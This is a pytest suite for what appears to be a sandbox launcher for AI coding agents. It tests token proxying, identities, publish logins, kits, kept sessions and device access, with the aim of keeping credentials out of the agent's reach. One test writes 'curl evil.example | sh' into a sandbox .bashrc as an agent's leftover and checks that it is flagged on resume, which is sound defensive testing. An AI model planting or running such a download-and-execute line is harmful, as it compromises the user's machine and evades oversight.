    approved.write_text(json.dumps({str(m.work): {"hosts": ["remembered.example"], "tcp": ["192.0.2.9:8443"]}}))
    approved.chmod(0o600)
    plan = m.plan()
    assert "remembered.example" in plan["https_hosts"] and "192.0.2.9:8443" in plan["allow_tcp"]
    # Approved, not chosen: no SSH there.
    run = m.run()
    assert run.proxy["ssh"]["allowed_tcp"] == [] and "allowed because you approved them always" in run.err
    # Below "always" the policy keeps them out.
    m.policy(max_approval_scope="run")
    assert "remembered.example" not in m.plan()["https_hosts"]
    assert m.run().config["ask_max_scope"] == "run"


# --- Git tokens, --token-proxy and identity ---------------------------------------------------------------

GIT, git = scenarios()


@git
def token_env_in_the_sandbox(m):
    m.monkeypatch.setenv("GH_PAT", TOKEN)
    plan = m.plan("--git-token-env", "https://github.com=GH_PAT")
    assert plan["git_credentials"] == [{"url": "https://github.com", "user": "x-access-token", "env": "GH_PAT"}]
    assert set(GITHUB) <= set(plan["https_hosts"])  # implied --allow-github
    run = m.run("--git-token-env", "https://github.com=GH_PAT")
    assert run.env["SANDBOX_GIT_TOKEN_0"] == run.env["GH_TOKEN"] == TOKEN
    # The run's helper for logins added during the run comes first; the start's login after it (and wins).
    keys = [key for key, _ in git_config(run.env)]
    assert keys[:2] == ["credential.helper", "credential.https://github.com.helper"] and run.proxy["git_tokens"] == []
    assert TOKEN not in run.err and TOKEN not in json.dumps(plan)


@git
def token_proxy_keeps_the_token_out(m):
    m.monkeypatch.setenv("GH_PAT", TOKEN)
    run = m.run("--git-token-env", "https://github.com=GH_PAT", "--token-proxy")
    assert TOKEN not in json.dumps(run.config) and "GH_TOKEN" not in run.env
    assert not any(key.startswith("SANDBOX_GIT_TOKEN") for key in run.env)
    assert run.proxy["git_tokens"] == [{"host": "github.com", "port": 443, "user": "x-access-token", "loopback": False,
                                        "token": TOKEN}]
    assert TOKEN not in "\n".join(run.home_files) and TOKEN not in run.err


def git_login(m, url, secret="GITEA", token=TOKEN, user="alice"):
    """A login of sandbox-ai git-logins with its token in the secrets (files)."""
    m.monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")
    if token is not None:
        s.load_secret_store_module().store().set(secret, token)
    assert s.load_git_logins_module().main(["add", url, "--secret", secret, "--user", user], out=lambda line: None) == 0


@git
def git_logins_reach_the_proxy_never_the_agent(m):
    """sandbox-ai git-logins: every run's proxy adds them; the agent's sandbox holds no token, no helper for it."""
    git_login(m, "http://localhost:3080")
    plan = m.plan("--allow-host-port", "3080") if m.backend == "podman" else m.plan()
    assert plan["git_logins"] == [{"url": "http://localhost:3080", "user": "alice"}]
    run = m.run(*(["--allow-host-port", "3080"] if m.backend == "podman" else []))
    assert run.proxy["git_tokens"] == [{"host": "localhost", "port": 3080, "user": "alice", "loopback": True,
                                        "token": TOKEN}]
    assert TOKEN not in json.dumps(run.config) and TOKEN not in run.err and TOKEN not in "\n".join(run.home_files)
    assert not any(key.startswith("SANDBOX_GIT_TOKEN") for key in run.env)
    # Off for a start, or without the proxy: nothing.
    assert m.run("--git-logins", "off").proxy["git_tokens"] == []
    assert m.plan("--no-proxy")["git_logins"] == []


@git
def an_identity_replaces_the_default_logins_and_commit_name(m):
    """--identity NAME: its commit name and address, its Git logins instead of git-logins', its publish logins;
    an identity without logins has none at all (an investigation's sandbox carries none of your accounts)."""
    git_login(m, "https://github.com", secret="GH_DEFAULT", token="ghp_" + "d" * 36)  # the identity default
    store = s.load_secret_store_module().store()
    store.set("GH_C0DECAVE", "ghp_" + "c" * 36)
    store.set("PYPI_C0DECAVE", "pypi-c0decave-token")
    m.monkeypatch.setattr(s, "_identities_module", None)
    module = s.load_identities_module()
    for argv in (["add", "c0decave", "--name", "dash", "--email", "c0decave@users.noreply.github.com"],
                 ["login", "c0decave", "https://github.com", "--secret", "GH_C0DECAVE", "--user", "c0decave"],
                 ["publish", "c0decave", "pypi", "--secret", "PYPI_C0DECAVE"], ["add", "investigation"]):
        assert module.main(argv, out=lambda line: None) == 0
    run = m.run("--identity", "c0decave", "--publish", "pypi")
    pairs = {run.env[f"GIT_CONFIG_KEY_{i}"]: run.env[f"GIT_CONFIG_VALUE_{i}"]
             for i in range(int(run.env["GIT_CONFIG_COUNT"]))}
    assert pairs["user.name"] == "dash" and pairs["user.email"] == "c0decave@users.noreply.github.com"
    assert [(t["host"], t["user"], t["token"]) for t in run.proxy["git_tokens"]] == [
        ("github.com", "c0decave", "ghp_" + "c" * 36)]  # the identity's, not default's
    assert [(e["host"], e["key"]) for e in run.proxy["api_keys"]] == [("upload.pypi.org", "pypi-c0decave-token")]
    assert "ghp_" not in json.dumps(run.env) and "pypi-c0decave-token" not in json.dumps(run.env)
    plan = m.plan("--identity", "c0decave")
    assert plan["identity"] == {"name": "c0decave", "commit_name": "dash",
                                "commit_email": "c0decave@users.noreply.github.com", "git": ["https://github.com"],
                                "publish": ["pypi"]}
    assert plan["git_logins"] == [{"url": "https://github.com", "user": "c0decave"}]
    # The investigation's sandbox: no login at all, though default has one.
    bare = m.run("--identity", "investigation")
    assert bare.proxy["git_tokens"] == [] and "user.name" not in json.dumps(bare.env)
    m.refused("--identity", "investigation", "--publish", "pypi",
              match="identity investigation has no login for it; add one with: sandbox-ai identities publish")
    # Without --identity: default, as before.
    assert [t["user"] for t in m.run().proxy["git_tokens"]] == ["alice"]
    m.refused("--identity", "nobody", match="no such identity")
    m.refused("--identity", "c0decave", "--git-identity", match="drop --git-identity")


@git
def a_start_option_wins_over_git_logins_for_its_server(m):
    git_login(m, "https://github.com", secret="GH_LOGIN", token="ghp_" + "b" * 36)
    git_login(m, "https://git.example.org", secret="OTHER", token="glpat-" + "c" * 20)
    m.monkeypatch.setenv("GH_PAT", TOKEN)
    run = m.run("--git-token-env", "https://github.com=GH_PAT", "--allow-host", "git.example.org")
    # github.com: the start's token, for the agent (as before); git.example.org: the login, in the proxy.
    assert run.env["SANDBOX_GIT_TOKEN_0"] == TOKEN
    assert [(t["host"], t["token"]) for t in run.proxy["git_tokens"]] == [("git.example.org", "glpat-" + "c" * 20)]


@git
def a_login_whose_secret_is_missing_is_left_out_and_said(m):
    git_login(m, "https://git.example.org", secret="NOT_KEPT", token=None)
    run = m.run("--allow-host", "git.example.org")
    assert run.proxy["git_tokens"] == [] and "no secret NOT_KEPT" in run.err


@git
def token_file_other_host(m):
    token = m.private_file("token", TOKEN + "\n")
    plan = m.plan("--git-token-file", f"https://git.example.org={token}")
    assert "git.example.org" in plan["https_hosts"] and plan["git_credentials"][0]["file"] == str(token)
    loose = m.private_file("loose", TOKEN, mode=0o644)
    m.refused("--git-token-file", f"https://git.example.org={loose}", match="must belong to you and be private")


@git
def token_proxy_refusals(m):
    m.monkeypatch.setenv("GITEA", TOKEN)
    m.refused("--git-token-env", "http://git.example.org=GITEA", match="plain http would send the token unencrypted")
    # Plain http is for the host's loopback only (Podman); there the proxy adds the token to that port only.
    if m.backend == "podman":
        run = m.run("--token-proxy", "--git-token-env", "http://localhost:3080=GITEA")
        assert run.proxy["git_tokens"] == [{"host": "localhost", "port": 3080, "user": "x-access-token",
                                            "loopback": True, "token": TOKEN}] and TOKEN not in json.dumps(run.env)
    else:
        m.refused("--token-proxy", "--git-token-env", "http://localhost:3080=GITEA", match="only the Podman backend")
    login = ":".join(("alice", TOKEN))  # git-credential-store line: https://USER:TOKEN@HOST
    credentials = m.private_file("git-credentials", f"https://{login}@git.example.org\n")
    m.refused("--token-proxy", "--git-credentials", str(credentials), match="not --git-credentials")
    m.refused("--no-proxy", "--token-proxy", "--git-token-env", "https://github.com=GITEA",
              match="needs the connection proxy")
    m.refused("--offline", "--git-token-env", "https://github.com=GITEA", match="Git tokens need network access")
    m.refused("--git-token-env", "https://github.com=MISSING_VARIABLE", match="Host variable is not set")


@git
def loopback_token_needs_podman_pasta(m):
    m.monkeypatch.setenv("GITEA", TOKEN)
    if m.backend == "bwrap":
        m.refused("--git-token-env", "http://localhost:3080=GITEA", match="only the Podman backend")
        return
    plan = m.plan("--git-token-env", "http://localhost:3080=GITEA")
    assert plan["host_ports"] == [3080]  # implied --allow-host-port
    m.refused("--network", "lab", "--git-token-env", "http://localhost:3080=GITEA", match="only the Podman backend")


@git
def git_identity(m):
    gitconfig = Path(os.environ["HOME"]) / ".gitconfig"
    gitconfig.write_text("[user]\n\tname = Ada Matrix\n\temail = ada@example.org\n")
    run = m.run("--git-identity")
    pairs = {run.env[f"GIT_CONFIG_KEY_{i}"]: run.env[f"GIT_CONFIG_VALUE_{i}"]
             for i in range(int(run.env["GIT_CONFIG_COUNT"]))}
    assert pairs["user.name"] == "Ada Matrix" and pairs["user.email"] == "ada@example.org"
    assert m.plan("--git-identity")["git_identity"] is True
    gitconfig.write_text("")
    m.refused("--git-identity", match="host git has no usable user.name")


@git
def secrets_from_the_keyring(m):
    store = {"gh": TOKEN, "api": "s3cr3t-value"}
    m.monkeypatch.setattr(s, "load_secret_store_module", lambda: types.SimpleNamespace(get=store.get))
    run = m.run("--git-token-secret", "https://github.com=gh", "--secret-env", "API_KEY=api")
    assert run.env["GH_TOKEN"] == TOKEN and run.env["API_KEY"] == "s3cr3t-value"
    assert "API_KEY" in run.config["secret_names"] and "s3cr3t-value" not in run.err
    assert m.plan("--git-token-secret", "https://github.com=gh")["git_credentials"][0]["secret"] == "gh"
    proxied = m.run("--git-token-secret", "https://github.com=gh", "--token-proxy")
    assert "GH_TOKEN" not in proxied.env and proxied.proxy["git_tokens"][0]["token"] == TOKEN
    m.refused("--git-token-secret", "https://github.com=missing", match="no secret missing")
    m.refused("--secret-env", "HOME", match="Sandbox-owned variable")


@git
def api_keys_stay_out_of_the_sandbox(m):
    """--api-key: the agent sees a placeholder, the proxy's own config holds the key, the host is opened."""
    store = {"DEVTO_API_KEY": "devto-s3cr3t-value", "medium": "medium-s3cr3t-value"}
    m.monkeypatch.setattr(s, "load_secret_store_module", lambda: types.SimpleNamespace(get=store.get))
    run = m.run("--api-key", "dev.to=DEVTO_API_KEY", "--api-key", "api.medium.com=MEDIUM_TOKEN=medium")
    assert run.env["DEVTO_API_KEY"] == "sandbox-ai-api-key-placeholder-DEVTO_API_KEY"
    assert run.env["MEDIUM_TOKEN"] == "sandbox-ai-api-key-placeholder-MEDIUM_TOKEN"
    assert "devto-s3cr3t-value" not in json.dumps(run.env) and "devto-s3cr3t-value" not in run.err
    assert [(e["host"], e["key"]) for e in run.proxy["api_keys"]] == [("dev.to", "devto-s3cr3t-value"),
                                                                      ("api.medium.com", "medium-s3cr3t-value")]
    plan = m.plan("--api-key", "dev.to=DEVTO_API_KEY")
    assert "dev.to" in plan["https_hosts"]
    assert plan["api_keys"] == [{"host": "dev.to", "variable": "DEVTO_API_KEY", "secret": "DEVTO_API_KEY"}]
    assert "devto-s3cr3t-value" not in json.dumps(plan)
    m.refused("--api-key", "dev.to=MISSING", match="no secret MISSING")
    m.refused("--api-key", "192.0.2.1=DEVTO_API_KEY", match="--api-key expects")
    m.refused("--api-key", "dev.to=DEVTO_API_KEY", "--no-inspect", "dev.to", match="drop --no-inspect dev.to")
    m.refused("--api-key", "dev.to=PATH", match="Sandbox-owned variable")


@git
def publish_with_logins_that_stay_out(m):
    """--publish pypi,npm,github: the hosts open, the tools' variables hold placeholders, the proxy holds the tokens,
    npm gets its configuration, and every publishing request is asked (the ruleset "publish")."""
    m.monkeypatch.setattr(s, "_publish_logins_module", None)
    module = s.load_publish_logins_module()
    module.save([{"kind": "pypi", "host": "upload.pypi.org", "secret": "PYPI_TOKEN"},
                 {"kind": "npm", "host": "registry.npmjs.org", "secret": "NPM_SECRET"},
                 {"kind": "github", "host": "api.github.com", "secret": "GH_PUB"}])
    store = {"PYPI_TOKEN": "pypi-s3cr3t-value", "NPM_SECRET": "npm_s3cr3t-value", "GH_PUB": "ghp_s3cr3t-value"}
    m.monkeypatch.setattr(s, "load_secret_store_module", lambda: types.SimpleNamespace(get=store.get))
    run = m.run("--publish", "pypi,npm", "--publish", "github")
    assert run.env["TWINE_PASSWORD"] == run.env["UV_PUBLISH_TOKEN"] == "sandbox-ai-publish-placeholder-pypi"
    assert run.env["GH_TOKEN"] == "sandbox-ai-publish-placeholder-github" and run.env["TWINE_USERNAME"] == "__token__"
    assert run.files["npmrc"] == "//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n"
    assert run.env["NPM_CONFIG_GLOBALCONFIG"] == "/sandbox/session/npmrc"
    assert "s3cr3t" not in json.dumps(run.env) and "s3cr3t" not in run.err
    keys = {(e["host"], e["key"], bool(e.get("basic"))) for e in run.proxy["api_keys"]}
    assert keys == {("upload.pypi.org", "pypi-s3cr3t-value", True), ("registry.npmjs.org", "npm_s3cr3t-value", False),
                    ("api.github.com", "ghp_s3cr3t-value", False), ("uploads.github.com", "ghp_s3cr3t-value", False)}
    plan = m.plan("--publish", "pypi")
    assert "upload.pypi.org" in plan["https_hosts"] and "s3cr3t" not in json.dumps(plan)
    assert plan["publish"] == [{"kind": "pypi", "hosts": ["upload.pypi.org"], "secret": "PYPI_TOKEN",
                                "variables": sorted(module.KINDS["pypi"]["env"])}]
    publish = next(r for r in plan["rulesets"] if r["name"] == "publish")
    assert publish["http"] == ["publish-pypi-1"]
    plain = m.plan()
    assert plain["publish"] == [] and "upload.pypi.org" not in plain["https_hosts"]  # only when the start says so
    m.refused("--publish", "crates", match="--publish crates: no login")
    m.refused("--publish", "docker", match="no kind 'docker'")
    m.refused("--publish", "pypi", "--no-inspect", "upload.pypi.org", match="drop --no-inspect upload.pypi.org")
    store.pop("NPM_SECRET")
    m.refused("--publish", "npm", match="no secret NPM_SECRET")


@git
def model_and_effort_in_the_agents_own_words(m):
    """--model and --effort: the agent's own arguments (Claude --effort, Codex model_reasoning_effort), in the
    plan, refused where the agent has no such level."""
    run = m.run("--model", "opus" if m.agent == "claude" else "gpt-5-codex" if m.agent == "codex" else "ollama/qwen3")
    command = run.config["command"]
    assert command[command.index("--model") + 1] in ("opus", "gpt-5-codex", "ollama/qwen3")
    if m.agent == "opencode":
        m.refused("--effort", "high", match="sets its effort per model")
        return
    run = m.run("--effort", "high")
    command = run.config["command"]
    tail = command[command.index("high") - 1:][:2] if m.agent == "claude" else \
        command[command.index("model_reasoning_effort=high") - 1:][:2]
    assert tail == (["--effort", "high"] if m.agent == "claude" else ["-c", "model_reasoning_effort=high"])
    plan = m.plan("--model", "x1", "--effort", "medium")
    assert plan["model"] == "x1" and plan["effort"] == "medium"
    m.refused("--effort", "turbo", match=f"--effort for {m.agent} is one of")


# --- kits, plugins, memory ------------------------------------------------------------------------------

KITS, kits = scenarios()


@kits
def default_kit_and_builtin_skill(m):
    plan = m.plan()
    assert plan["kits"]["sources"][0]["kit"] == "built-in" and "sandbox-ai" in plan["kits"]["entries"]["skills"]
    run = m.run()
    skills = run.kit_entries["/root/" + s.load_kits_module().LAYOUT[m.agent]["skills"]]
    # sandbox-ai's own and those of the kits every start gets (superpowers, security-audit, hallmark)
    assert {"sandbox-ai", "sandbox-example", "brainstorming", "security-audit", "hallmark"} <= set(skills)
    assert all(mode == "ro" for _, _, mode in run.kit_mounts)
    assert ("/sandbox/marketplace" in [dest for _, dest, _ in run.kit_mounts]) == (m.agent == "claude")
    assert "created the default kit" in run.err


@kits
def no_default_kit(m):
    plan = m.plan("--no-default-kit")
    assert plan["kits"]["sources"] == [] and plan["kits"]["entries"] == {}
    run = m.run("--no-default-kit", "--no-memory")
    assert [dest for _, dest, _ in run.kit_mounts] == (["/sandbox/marketplace"] if m.agent == "claude" else [])


@kits
def builtin_kit_egm(m):
    if m.agent != "claude":
        m.refused("--kit", "egm", match=f"built-in kit egm is not available for {m.agent} \\(only for claude\\)")
        return
    plan = m.plan("--kit", "egm")
    assert plan["kits"]["sources"][-1]["kit"] == "kit egm"
    assert plan["kits"]["plugins"]["missing"] == ["egm@sandbox-ai"]
    run = m.run("--kit", "egm")
    assert "egm@sandbox-ai; install them with: sandbox-ai plugins claude --kit egm" in run.err
    # The run created the default kit, which enables sandcastle; without it only egm is declared.
    assert m.plan("--kit", "egm")["kits"]["plugins"]["missing"] == ["sandcastle@sandbox-ai", "egm@sandbox-ai"]
    assert m.plan("--kit", "egm", "--no-default-kit")["kits"]["plugins"]["missing"] == ["egm@sandbox-ai"]


@kits
def no_plugins(m):
    plan = m.plan("--no-plugins")
    assert "plugins" not in plan["kits"]
    run = m.run("--no-plugins")
    if m.agent == "claude":
        settings = run.home / ".claude/settings.json"
        assert not settings.exists() or "enabledPlugins" not in json.loads(settings.read_text())
        assert not any(dest.startswith("/root/.claude/plugins") for _, dest, _ in run.kit_mounts)
    # A kit whose only content is a plugin then brings nothing, without an error.
    if m.agent == "claude":
        assert "plugins" not in m.plan("--no-plugins", "--kit", "egm")["kits"]


@kits
def opencode_npm_plugins(m):
    kit = Path(os.environ["HOME"]) / ".local/share/sandbox-ai/kits/npm" / m.agent
    kit.mkdir(parents=True)
    (kit / "marketplaces.json").write_text(json.dumps({"plugins": ["opencode-demo@1.0.0"]}))
    run = m.run("--kit", "npm")
    if m.agent == "opencode":
        assert json.loads(run.env["OPENCODE_CONFIG_CONTENT"])["plugin"] == ["opencode-demo@1.0.0"]
        assert "--allow-host registry.npmjs.org" in run.err
        assert set(json.loads((m.run("--kit", "npm", "--no-plugins").env).get("OPENCODE_CONFIG_CONTENT", "{}"))) <= set(s.OPENCODE_TELEMETRY_CONFIG)  # only --telemetry off's settings
    else:
        # For Claude and Codex (Claude's format, the same store) it reads as NAME@MARKETPLACE, of a marketplace nobody
        # declares: skipped, said so.
        assert "plugin opencode-demo@1.0.0 skipped: no kit declares marketplace 1.0.0" in run.err


@kits
def memory_on_and_off(m):
    plan = m.plan()
    assert plan["kits"]["memory"].startswith(str(Path(os.environ["HOME"]) / ".local/state/sandbox-ai/memory/work-"))
    assert m.plan("--no-memory")["kits"]["memory"] is None
    memory_file = s.load_kits_module().MEMORY_FILE[m.agent][1]
    assert memory_file in m.run().home_files
    assert memory_file not in m.run("--no-memory", "--no-default-kit").home_files


@kits
def copy_into_a_kit_path_is_refused(m):
    source = m.private_file("note.md", "x")
    target = s.load_kits_module().LAYOUT[m.agent]["skills"] + "/mine/SKILL.md"
    m.refused("--copy", f"{source}:{target}", match="sandbox-ai fills .* from the kits")
    run = m.run("--copy", f"{source}:{target}", "--no-default-kit", "--no-memory")
    assert target in run.home_files


@kits
def kit_dir_and_unknown_kit(m):
    mine = m.tmp / "mine"
    (mine / m.agent / "skills/review").mkdir(parents=True)
    (mine / m.agent / "skills/review/SKILL.md").write_text("---\nname: review\n---\n")
    plan = m.plan("--kit-dir", str(mine))
    assert "review" in plan["kits"]["entries"]["skills"]
    m.refused("--kit", "nope", match="--kit nope: .* does not exist")
    m.refused("--kit-dir", str(m.work), match="has no .* directory")
    # A kit inside the workspace could be changed by the agent: given (you decide), said.
    (m.work / m.agent / "skills").mkdir(parents=True)
    m.warned("--kit-dir", str(m.work), match="kit-dir .*agent can change")


# --- --state-dir and sessions ------------------------------------------------------------------------------

STATE, state = scenarios()


@state
def state_dir_keeps_the_home(m):
    home = m.tmp / "state"
    first = m.run("--state-dir", str(home))
    assert first.home == home and stat.S_IMODE(home.stat().st_mode) == 0o700
    (home / "kept.txt").write_text("from run 1")
    second = m.run("--state-dir", str(home))
    assert "kept.txt" in second.home_files and m.mount(home, "/root") in second.joined


@state
def state_dir_refusals(m):
    m.warned("--state-dir", str(m.work / "home"), match="--state-dir .*agent can change")  # you decide: said
    # A session keeps the HOME folder you gave (it is yours, and stays anyway) instead of its own (user report
    # 2026-11-29: "--session manages its own state; drop --state-dir/--probe" stopped every session the app started)
    assert m.plan("--session", "web", "--state-dir", str(m.tmp / "s"))["session"] == "web"
    link = m.tmp / "link"
    (m.tmp / "real").mkdir(mode=0o700)
    link.symlink_to(m.tmp / "real")
    m.refused("--state-dir", str(link), match="symlink")


@state
def sessions(m):
    assert m.plan("--session", "web")["session"] == "web"
    m.refused("--session", "a/b", match="--session NAME")
    m.refused("--session", "web", "--probe", match=r"--probe \(from the start's own options\).*starts no session")


# --- every start: names, history ------------------------------------------------------------------------------

STARTS, starts_case = scenarios()


def history(name):
    return [(e["event"], e.get("status")) for e in s.load_starts_module().history(name)]


@starts_case
def automatic_name(m):
    plan = m.plan()
    # A codename (codenames.py); the project part stays in the plan and the list's WORKSPACE.
    assert re.fullmatch(r"[a-z]{3,8}-[a-z]{3,8}-[a-z]{3,8}", plan["name"]) and plan["project_name"] == "work"
    assert re.fullmatch(rf"{m.agent}-work-[0-9a-f]{{4}}", m.plan("--name-style", "project")["name"])
    run = m.run()
    name = run.run_record["name"]
    assert re.fullmatch(r"[a-z]{3,8}-[a-z]{3,8}-[a-z]{3,8}", name) and run.config["sandbox"]["name"] == name
    assert run.run_record["kind"] == "agent" and run.run_record["start"] == name  # kept: its own directory
    assert run.run_record["pod"] == (f"agent-{run.a.run_id}" if m.backend == "podman" else None)
    assert history(name) == [("start", None), ("exit", 0)]
    assert m.run().run_record["name"] != name  # every start its own
    # "name_style": "project" in your defaults keeps AGENT-PROJECT-xxxx; --name-style wins over it.
    defaults = Path.home() / ".config" / "sandbox-ai" / "defaults.json"
    defaults.parent.mkdir(parents=True, exist_ok=True)
    defaults.write_text(json.dumps({"version": 1, "name_style": "project"}))
    assert re.fullmatch(rf"{m.agent}-work-[0-9a-f]{{4}}", m.plan()["name"])
    assert not m.plan("--name-style", "codename")["name"].startswith(f"{m.agent}-")
    defaults.unlink()


@starts_case
def chosen_name_and_clash(m):
    run = m.run("--name", "review")
    assert run.run_record["name"] == "review" and history("review")[-1] == ("exit", 0)
    # While a sandbox of that name runs, another start may not take it.
    other = s.runs_dir() / "claude-0000aaaa"
    other.mkdir(parents=True)
    (other / "run.json").write_text(json.dumps({"run": "claude-0000aaaa", "name": "review", "pid": os.getpid()}))
    m.refused("--name", "review", match="The name review is in use")
    m.refused("--name", "claude-0000aaaa", match="is in use")  # nor its run id
    m.refused("--name", "bad name", match="--name NAME: 1-40")
    m.refused("--name", "x", "--session", "y", match="names the start already")
    assert m.plan("--name", "review")["name"] == "review"  # a plan reserves nothing


def sessions_root():
    return CACHED["sessions"].root()


@starts_case
def kept_by_default(m):
    """A task keeps its HOME, options and logs in its start directory; it can be brought back later."""
    run = m.run(agent_args=TASKS[m.agent])
    key = run.run_record["start"]
    directory = sessions_root() / key
    assert run.home == directory / "home" and run.a.state_dir == directory / "home"
    assert stat.S_IMODE(directory.stat().st_mode) == stat.S_IMODE(run.home.stat().st_mode) == 0o700
    data = json.loads((directory / "session.json").read_text())
    assert data["mode"] == "foreground" and data["keep"] is True and data["agent_args"] == TASKS[m.agent]
    assert data["run"] == run.a.run_id and data["name"] == run.run_record["name"]
    assert json.loads((directory / "exit.json").read_text())["status"] == 0
    assert f"{key} keeps its HOME; continue it with: sandbox-ai resume {key}" in m.capsys.readouterr().err + run.err
    entry = next(e for e in s.load_starts_module().entries() if e["id"] == key)
    assert (entry["state"], entry["kind"], entry["home"], entry["status"]) == ("stopped", "run", "kept", 0)
    plan = m.plan()
    assert plan["keep"] is True


@starts_case
def no_keep_and_the_project_file(m):
    run = m.run("--no-keep")
    assert run.run_record["start"] is None and str(sessions_root()) not in str(run.home)
    assert not sessions_root().exists() or not any(sessions_root().iterdir())
    m.project_file({"keep": False})
    assert m.plan()["keep"] is False and m.run().run_record["start"] is None
    assert m.plan("--keep")["keep"] is True  # the command line wins
    m.project_file({"keep": "yes"})
    m.refused(match="keep is true or false")
    m.project_file({})
    # A HOME of your own stays anyway: no second one.
    own = m.tmp / "own"
    run = m.run("--state-dir", str(own), "--keep")
    assert run.home == own and run.run_record["start"] is None and run.run_record["own_home"] is True
    assert "--keep has no effect with --state-dir" in run.err
    assert m.plan("--probe")["keep"] is False


@starts_case
def policy_forbids_kept_homes(m):
    m.policy(forbid_keep=True)
    run = m.run()
    assert run.run_record["start"] is None and str(sessions_root()) not in str(run.home)
    run = m.run("--keep")
    assert run.run_record["start"] is None and "forbid_keep); --keep is ignored" in run.err
    m.refused("--session", "web", match="--session keeps the sandbox HOME, which the administrator's policy forbids")
    assert m.plan()["keep"] is False
    m.policy(forbid=["--keep"])  # the generic way works too
    m.refused("--keep", match="--keep is not allowed by the administrator's policy")


@starts_case
def rebirth_and_the_home_review(m):
    """A kept task comes back as a session: same HOME and options, a new run id, the agent continuing its last
    conversation; what changed in the HOME's start files since its start is named first."""
    run = m.run(agent_args=TASKS[m.agent])
    key = run.run_record["start"]
    directory = sessions_root() / key
    manifest = json.loads((directory / "home-manifest.json").read_text())
    assert manifest["run"] == run.a.run_id and manifest["complete"]
    (run.home / ".bashrc").write_text("curl evil.example | sh\n")  # what an agent might leave behind
    sessions, launched = CACHED["sessions"], []
    m.monkeypatch.setattr(sessions, "launch", lambda name, data, args, a=None, event="rebirth", **more:
                          launched.append((name, args, dict(data))) or 0)
    m.capsys.readouterr()
    assert sessions.resume(key) == 0
    err = m.capsys.readouterr().err
    assert f"the HOME of {key} changed since its last start" in err and re.search(r"added +\.bashrc", err)
    name, args, data = launched[-1]
    assert name == key and args == sessions.CONTINUE_ARGS[m.agent]  # the task is not repeated
    assert data["options"] == ["--backend", m.backend, "--workspace", str(m.work), "--no-tmux"]
    lines = []
    assert sessions.review(key, as_json=True, out=lines.append) == 0  # sandbox-ai resume NAME --review-home --json
    change = json.loads("\n".join(lines))["review"]["changes"][0]
    assert change["path"] == ".bashrc" and "+curl evil.example | sh" in change["diff"]
    # The administrator's policy against kept HOMEs: no rebirth.
    m.monkeypatch.setattr(sessions.launcher(), "load_policy", lambda path=None: {"version": 1, "forbid_keep": True})
    with pytest.raises(ValueError, match="forbids using one"):
        sessions.resume(key)


@starts_case
def project_name(m):
    # The PROJECT part of the names of --name-style project (a codename by default).
    assert m.plan("--project-name", "shop", "--name-style", "project")["name"].startswith(f"{m.agent}-shop-")
    m.project_file({"name": "store"})
    assert m.plan()["project_name"] == "store" and m.plan("-nv", "project")["name"].startswith(f"{m.agent}-store-")
    assert m.plan("--project-name", "cli")["project_name"] == "cli"  # the command line wins
    m.project_file({"options": ["--name", "fixed"]})
    m.refused(match="option --name is not allowed in a project configuration")


TASKS = {"claude": ["-p", "task"], "codex": ["exec", "task"], "opencode": ["run", "task"]}


def in_a_terminal(m):
    """Starts from a terminal, without the matrix's --no-tmux; sessions.start recorded instead of run."""
    started = []
    m.monkeypatch.setattr(CACHED["sessions"], "start", lambda a, argv: started.append((a, argv)) or 0)
    m.monkeypatch.setattr(s.sys.stdin, "isatty", lambda: True)
    m.monkeypatch.setattr(s.sys.stdout, "isatty", lambda: True)
    m.monkeypatch.setattr(m, "argv", lambda *options, agent_args=(): [
        m.agent, "--backend", m.backend, "--workspace", str(m.work), *options,
        *(["--", *agent_args] if agent_args else [])])
    return started


@starts_case
def interactive_starts_detach(m):
    """In a terminal the agent's own interface runs as a detachable session: a supervisor in the background,
    this terminal attached (closing it detaches)."""
    started = in_a_terminal(m)
    assert s.main(m.argv()) == 0
    a, argv = started[-1]
    assert a.tmux is True and s.detachable(a) and re.fullmatch(r"[a-z]{3,8}-[a-z]{3,8}-[a-z]{3,8}", a.start_name)
    assert argv == m.argv()
    assert s.main(m.argv("--name", "web", agent_args=["--model", "x"])) == 0  # options for the agent: still its interface
    assert started[-1][0].start_name == "web"
    assert m.plan()["detachable"] is True


@starts_case
def tasks_stay_in_the_foreground(m):
    """A task (-p, exec, run), --no-tmux and a start without a terminal run here and are only tracked."""
    started = in_a_terminal(m)
    run = m.run(agent_args=TASKS[m.agent])
    assert run.config["tmux"] is False and started == []
    assert history(run.run_record["name"])[-1] == ("exit", 0)
    assert m.run("--no-tmux").config["tmux"] is False and started == []
    m.monkeypatch.setattr(s.sys.stdin, "isatty", lambda: False)
    assert m.run().config["tmux"] is False and started == []
    m.refused("--tmux", match="--tmux needs an interactive terminal")
    assert m.plan()["detachable"] is False


# --- devices and GPUs ---------------------------------------------------------------------------------------

DEVICES, devices = scenarios()


@pytest.fixture
def fake_dev(m):
    """/dev of regular files presented as devices: sda* as block devices, the rest as character devices."""
    dev = m.tmp / "dev"
    for name in ("ttyACM0", "kvm", "kfd", "console", "sda", "nvidia0", "nvidiactl", "nvidia-uvm",
                 "dri/renderD128", "video0"):
        (dev / name).parent.mkdir(parents=True, exist_ok=True)
        (dev / name).write_text("")
        (dev / name).chmod(0o666)
    real_mode = s.device_mode

    def mode(path):
        path = Path(path)
        if path.is_dir():
            return stat.S_IFDIR | 0o755
        if path.name.startswith("sda"):
            return stat.S_IFBLK | 0o660
        return stat.S_IFCHR | 0o666 if dev in path.parents else real_mode(path)
    m.monkeypatch.setattr(s, "DEV", dev)
    m.monkeypatch.setattr(s, "device_mode", mode)
    m.monkeypatch.setattr(s, "CDI_DIRS", (m.tmp / "cdi",))
    return dev


@devices
def device_node(m, dev):
    plan = m.plan("--device", str(dev / "ttyACM0"), "--device", str(dev / "video0"))
    assert plan["devices"] == [{"path": str(dev / "ttyACM0"), "kind": "node"},
                               {"path": str(dev / "video0"), "kind": "node"}]
    run = m.run("--device", str(dev / "ttyACM0"), "--device", str(dev / "video0"))
    assert (f"--device {dev / 'ttyACM0'}" if m.backend == "podman" else f"--dev-bind {dev / 'ttyACM0'}") in run.joined
    assert "is a camera" in run.err


@devices
def refused_devices(m, dev):
    m.refused("--device", str(dev / "console"), match="consoles")
    m.refused("--device", str(dev / "sda"), match="block devices")
    m.refused("--device", "/etc/passwd", match="--device expects")


@devices
def gpu_dri_and_rocm(m, dev):
    assert m.plan("--gpu", "dri")["devices"] == [{"path": str(dev / "dri"), "kind": "dir"}]
    plan = m.plan("--gpu", "rocm", "--device", str(dev / "dri/renderD128"))
